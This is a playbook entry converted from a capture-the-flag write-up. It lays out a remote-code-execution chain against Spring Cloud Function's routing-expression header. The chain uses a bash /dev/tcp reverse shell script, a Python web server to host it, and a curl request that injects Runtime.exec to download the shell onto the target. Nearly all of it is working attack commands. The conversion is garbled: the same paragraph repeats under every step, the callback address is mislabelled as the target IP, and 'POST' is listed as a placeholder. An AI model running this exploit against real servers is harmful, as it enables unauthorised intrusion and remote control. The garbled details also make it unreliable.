---
id: challenge-spring-cloud-function-rce-f3e989
name: spring cloud function rce
description: First create a reverse shell script in local machine. Then start a web server for uploading it. Now remote code execution with target website as below. Our reverse shell script is uploaded. Start a listener in local machine. Remote code execution again to reverse shell. We should get a shell.
category: pwn
triggers: [spring cloud function rce, general, unknown, spring, cloud, function, rce]
tools: [curl, wget, netcat, python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-ff5356cbee43
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# spring cloud function rce

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-ff5356cbee43.json` (`TECH-951D436B7545B6D2`)
**Source validation:** `imported`

## When to use

- spring cloud function rce
- general
- Unknown

## Steps

### 1. Reverse Shell

First create a reverse shell script in local machine. Then start a web server for uploading it. Now remote code execution with target website as below. Our reverse shell script is uploaded. Start a listener in local machine. Remote code execution again to reverse shell. We should get a shell.

```bash
#!/bin/bash
bash -i >& /dev/tcp/{target_ip}/4444 0>&1
```

### 2. Reverse Shell (command 2)

First create a reverse shell script in local machine. Then start a web server for uploading it. Now remote code execution with target website as below. Our reverse shell script is uploaded. Start a listener in local machine. Remote code execution again to reverse shell. We should get a shell.

```bash
python3 -m http.server
```

### 3. Reverse Shell (command 3)

First create a reverse shell script in local machine. Then start a web server for uploading it. Now remote code execution with target website as below. Our reverse shell script is uploaded. Start a listener in local machine. Remote code execution again to reverse shell. We should get a shell.

```bash
curl -X POST  https://example.com:8080/functionRouter -H 'spring.cloud.function.routing-expression:T(java.lang.Runtime).getRuntime().exec("wget http://{target_ip}/shell -O /tmp/shell")' --data-raw 'data' -v
```

## Placeholders to review

`POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
